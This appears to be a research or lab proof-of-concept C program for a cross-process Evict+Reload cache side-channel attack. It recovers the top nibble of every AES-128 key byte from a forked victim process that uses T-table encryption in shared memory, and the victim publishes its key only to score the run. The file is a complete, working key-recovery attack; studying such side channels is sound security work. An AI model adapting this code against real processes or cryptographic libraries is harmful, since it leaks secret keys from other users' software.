/* =============================================================================
 * phase2_2proc.c  —  TWO-PROCESS attack (the real Stage 1 threat model)
 * =============================================================================
 *   child  = VICTIM   : holds a SECRET key, encrypts chosen plaintexts using
 *                       the SHARED Te tables. The attacker never reads its memory.
 *   parent = ATTACKER : cross-process Evict+Reload on the shared tables ->
 *                       recovers the top nibble of all 16 key bytes.
 * Both pinned to core 1 (shared L1). Tables live in shared memory, so both
 * processes touch the SAME physical cache lines.
 *
 * FAST version: evicts with the L1 eviction set (not a 2.5 MB thrash) so we can
 * afford 8000 samples per nibble, which beats the extra context-switch noise.
 * Detection = L1 residency (threshold between L1 and L2). Watches a MIDDLE line
 * (line 8) to dodge cache set 0, which context switches pollute most.
 *
 *     gcc -O2 phase2_2proc.c -o phase2_2proc && ./phase2_2proc   (16/16 in ~1 min)
 * ---------------------------------------------------------------------------*/
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sched.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/wait.h>

/* ===== AES-128 victim — identical to aes_ttable.c (fully commented there) == */
static const uint8_t sbox[256]={
0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16};
static const uint8_t Rcon[11]={0,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36};
uint32_t *Te0,*Te1,*Te2,*Te3;     /* POINTERS into the shared region (not arrays) */
static uint32_t RK[44];           /* per-process: the victim fills its own copy  */
#define ROTR32(x,n) (((x)>>(n))|((x)<<(32-(n))))
#define GETU32(p) (((uint32_t)(p)[0]<<24)^((uint32_t)(p)[1]<<16)^((uint32_t)(p)[2]<<8)^((uint32_t)(p)[3]))
#define PUTU32(p,v) do{(p)[0]=(uint8_t)((v)>>24);(p)[1]=(uint8_t)((v)>>16);(p)[2]=(uint8_t)((v)>>8);(p)[3]=(uint8_t)(v);}while(0)
static inline uint8_t xtime(uint8_t x){ return (uint8_t)((x<<1)^((x>>7)*0x1b)); }
static void aes_init(void){
    for(int x=0;x<256;x++){ uint8_t s=sbox[x],s2=xtime(s),s3=s2^s;
        uint32_t t=((uint32_t)s2<<24)|((uint32_t)s<<16)|((uint32_t)s<<8)|s3;
        Te0[x]=t; Te1[x]=ROTR32(t,8); Te2[x]=ROTR32(t,16); Te3[x]=ROTR32(t,24);} }
static void aes_set_key(const uint8_t key[16]){
    for(int i=0;i<4;i++) RK[i]=GETU32(key+4*i);
    for(int i=4;i<44;i++){ uint32_t t=RK[i-1];
        if(i%4==0){ t=ROTR32(t,24);
            t=((uint32_t)sbox[(t>>24)&0xff]<<24)^((uint32_t)sbox[(t>>16)&0xff]<<16)^((uint32_t)sbox[(t>>8)&0xff]<<8)^((uint32_t)sbox[t&0xff]);
            t^=(uint32_t)Rcon[i/4]<<24; }
        RK[i]=RK[i-4]^t; } }
static void aes_encrypt(const uint8_t in[16], uint8_t out[16]){
    uint32_t s0,s1,s2,s3,t0,t1,t2,t3;
    s0=GETU32(in)^RK[0]; s1=GETU32(in+4)^RK[1]; s2=GETU32(in+8)^RK[2]; s3=GETU32(in+12)^RK[3];
    for(int r=1;r<10;r++){
        t0=Te0[s0>>24]^Te1[(s1>>16)&0xff]^Te2[(s2>>8)&0xff]^Te3[s3&0xff]^RK[4*r+0];
        t1=Te0[s1>>24]^Te1[(s2>>16)&0xff]^Te2[(s3>>8)&0xff]^Te3[s0&0xff]^RK[4*r+1];
        t2=Te0[s2>>24]^Te1[(s3>>16)&0xff]^Te2[(s0>>8)&0xff]^Te3[s1&0xff]^RK[4*r+2];
        t3=Te0[s3>>24]^Te1[(s0>>16)&0xff]^Te2[(s1>>8)&0xff]^Te3[s2&0xff]^RK[4*r+3];
        s0=t0;s1=t1;s2=t2;s3=t3; }
    t0=((uint32_t)sbox[s0>>24]<<24)^((uint32_t)sbox[(s1>>16)&0xff]<<16)^((uint32_t)sbox[(s2>>8)&0xff]<<8)^sbox[s3&0xff]^RK[40];
    t1=((uint32_t)sbox[s1>>24]<<24)^((uint32_t)sbox[(s2>>16)&0xff]<<16)^((uint32_t)sbox[(s3>>8)&0xff]<<8)^sbox[s0&0xff]^RK[41];
    t2=((uint32_t)sbox[s2>>24]<<24)^((uint32_t)sbox[(s3>>16)&0xff]<<16)^((uint32_t)sbox[(s0>>8)&0xff]<<8)^sbox[s1&0xff]^RK[42];
    t3=((uint32_t)sbox[s3>>24]<<24)^((uint32_t)sbox[(s0>>16)&0xff]<<16)^((uint32_t)sbox[(s1>>8)&0xff]<<8)^sbox[s2&0xff]^RK[43];
    PUTU32(out,t0);PUTU32(out+4,t1);PUTU32(out+8,t2);PUTU32(out+12,t3); }
/* ===== end AES victim ===== */

static volatile uint8_t g_sink;
static inline uint64_t time_access(const volatile uint8_t *p){
    uint64_t a,b; uint8_t v;
    __asm__ volatile("rdcycle %0":"=r"(a)::"memory");
    v=*p;
    __asm__ volatile("rdcycle %0":"=r"(b):"r"(v):"memory");
    g_sink=v; return b-a; }
static void pin(int core){ cpu_set_t s; CPU_ZERO(&s); CPU_SET(core,&s); sched_setaffinity(0,sizeof(s),&s); }

/* shared control block: the handshake + chosen plaintext + (for scoring) key  */
typedef struct {
    volatile uint64_t req, ack;   /* attacker bumps req; victim sets ack=req    */
    volatile int finished;        /* attacker sets this to tell victim to exit  */
    volatile uint8_t pt[16];      /* attacker-chosen plaintext                  */
    volatile uint8_t truth[16];   /* victim publishes its key here (scoring only)*/
} ctrl_t;

#define CORE 1
#define PAGE 4096
#define EV_N 24                   /* a few more than L1's 8 ways -> reliable     */
#define SAMPLES 8000              /* cheap now -> many samples beat the noise    */
#define MON_LINE 8                /* watch a MIDDLE line, not set-0              */

/* ---- L1 eviction set for the watched shared line ------------------------- */
static uint8_t *evbuf; static volatile uint8_t *evset[EV_N];
static void make_evset(const volatile void *t){ uintptr_t o=(uintptr_t)t&0xFC0; for(int k=0;k<EV_N;k++) evset[k]=evbuf+o+(size_t)k*PAGE; }
static inline void evict_l1(void){ uint8_t s=0; for(int r=0;r<2;r++) for(int k=0;k<EV_N;k++) s+=*evset[k]; g_sink=s; }
static int cmp_u64(const void*a,const void*b){uint64_t x=*(const uint64_t*)a,y=*(const uint64_t*)b;return (x>y)-(x<y);}

int main(void){
    /* shared region: page 0 = control block, page 1 = the Te tables          */
    size_t rsz=16*1024;
    void *region=mmap(NULL,rsz,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
    if(region==MAP_FAILED){ perror("mmap"); return 1; }
    memset(region,0,rsz);
    ctrl_t *ctrl=(ctrl_t*)region;
    Te0=(uint32_t*)((uint8_t*)region+PAGE); Te1=Te0+256; Te2=Te1+256; Te3=Te2+256;
    aes_init();                               /* build tables in SHARED memory  */

    pid_t pid=fork();
    if(pid<0){ perror("fork"); return 1; }

    if(pid==0){
        /* ---------------- VICTIM (child) ---------------- */
        pin(CORE);
        /* secret key from the child's OWN seed; parent cannot predict it      */
        srand((unsigned)time(NULL) ^ (getpid()<<16) ^ 0x5bd1e995u);
        uint8_t kv[16]; for(int i=0;i<16;i++) kv[i]=rand()&0xFF;
        aes_set_key(kv);                      /* RK stays in child's memory     */
        for(int i=0;i<16;i++) ctrl->truth[i]=kv[i];  /* publish only for scoring */
        uint64_t a=0;
        for(;;){
            /* wait for a new request (or exit if told to finish)             */
            while(ctrl->req==a){ if(ctrl->finished) _exit(0); sched_yield(); }
            if(ctrl->finished) _exit(0);
            a=ctrl->req; __sync_synchronize();
            uint8_t in[16],out[16];
            for(int i=0;i<16;i++) in[i]=ctrl->pt[i];
            aes_encrypt(in,out);              /* touches the SHARED tables      */
            g_sink ^= out[0]^out[7]^out[15];  /* use ct -> keep encryption alive*/
            __sync_synchronize();
            ctrl->ack=a;                      /* "done"                         */
        }
    }

    /* ---------------- ATTACKER (parent) ---------------- */
    pin(CORE);
    srand((unsigned)time(NULL)+777);
    if(posix_memalign((void**)&evbuf,PAGE,(size_t)(EV_N+2)*PAGE)){ return 1; }
    memset(evbuf,1,(size_t)(EV_N+2)*PAGE);

    uint32_t *tables[4]={Te0,Te1,Te2,Te3};
    uint64_t rc=0;                            /* request counter                */

    /* calibrate L1 (resident) vs L2 (after evict_l1) on a watched line        */
    const volatile uint8_t *m0=(const volatile uint8_t*)Te0 + MON_LINE*64;
    make_evset(m0);
    enum{C=1000}; static uint64_t cs[C];
    for(int i=0;i<C;i++){ (void)*m0; cs[i]=time_access(m0); }
    qsort(cs,C,sizeof cs[0],cmp_u64); uint64_t t_l1=cs[C/2];
    for(int i=0;i<C;i++){ (void)*m0; evict_l1(); cs[i]=time_access(m0); }
    qsort(cs,C,sizeof cs[0],cmp_u64); uint64_t t_l2=cs[C/2];
    uint64_t thresh=(t_l1+t_l2)/2; if(thresh<=t_l1+2) thresh=t_l1+3;
    printf("calibration: L1=%llu L2=%llu -> threshold=%llu cycles\n",
        (unsigned long long)t_l1,(unsigned long long)t_l2,(unsigned long long)thresh);
    printf("byte | table | recovered | actual | ok\n");
    printf("-----+-------+-----------+--------+----\n"); fflush(stdout);

    int correct=0; uint8_t rec[16];
    for(int j=0;j<16;j++){
        const volatile uint8_t *mon=(const volatile uint8_t*)tables[j&3] + MON_LINE*64;
        make_evset(mon);                      /* eviction set for this line     */
        double rate[16]; int best=0;
        for(int n=0;n<16;n++){
            int hits=0;
            for(int s=0;s<SAMPLES;s++){
                for(int i=0;i<16;i++) ctrl->pt[i]=rand()&0xFF;  /* random plaintext */
                ctrl->pt[j]=(uint8_t)((n<<4)|(rand()&0x0F));    /* fix byte j nibble*/
                evict_l1();                   /* watched shared line -> cold     */
                __sync_synchronize();
                uint64_t r=++rc; ctrl->req=r; /* ask victim to encrypt           */
                while(ctrl->ack!=r) sched_yield();   /* wait until done          */
                __sync_synchronize();
                if(time_access(mon)<thresh) hits++;  /* reload: was it hot?      */
            }
            rate[n]=(double)hits/SAMPLES;
            if(rate[n]>rate[best]) best=n;
        }
        rec[j]=(uint8_t)(MON_LINE ^ best);    /* recover: line ^ winning nibble  */
        int act=ctrl->truth[j]>>4, ok=(rec[j]==act);  /* read truth only to score */
        correct+=ok;
        printf("  %2d |  Te%d  |    0x%X    |  0x%X   | %s\n", j, j&3, rec[j], act, ok?"OK":"X");
        fflush(stdout);
    }

    ctrl->finished=1; __sync_synchronize();   /* tell the victim to exit         */
    waitpid(pid,NULL,0);

    printf("\n%d / 16 key-byte nibbles recovered ACROSS PROCESSES  (%d key bits)\n", correct, correct*4);
    return correct!=16;
}
